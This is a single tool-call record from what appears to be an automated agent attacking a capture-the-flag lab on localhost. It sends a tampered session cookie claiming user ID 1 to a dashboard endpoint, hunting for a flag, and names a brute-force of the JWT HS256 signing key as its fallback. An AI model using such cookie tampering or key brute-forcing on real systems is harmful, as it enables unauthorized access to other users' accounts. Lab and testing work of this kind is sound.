# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, fallback to brute_jwt_hs256_key if session tampering also rejected","directly_call_identifier":"tamper_session_user_id_1_valid_sig","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: auth_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJ1c2VyX2lkIjoxMDAzMiwidXNlcl90eXBlIjoiY3VzdG9tZXIifQ.ubKxvL3U9FouYhgqbsNNfV7C6iaVCJ83foZ1bq8roEs; session=eyJ1c2VyX2lkIjoxfQ.ahgMQg.md8AzbzUB5ieIL_Stqj2zi9WV_c","keyword":"flag","method":"GET","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32793/dashboard"},"next_movements":[{"id":"tamper_session_cookie","op":"done"}]}
```

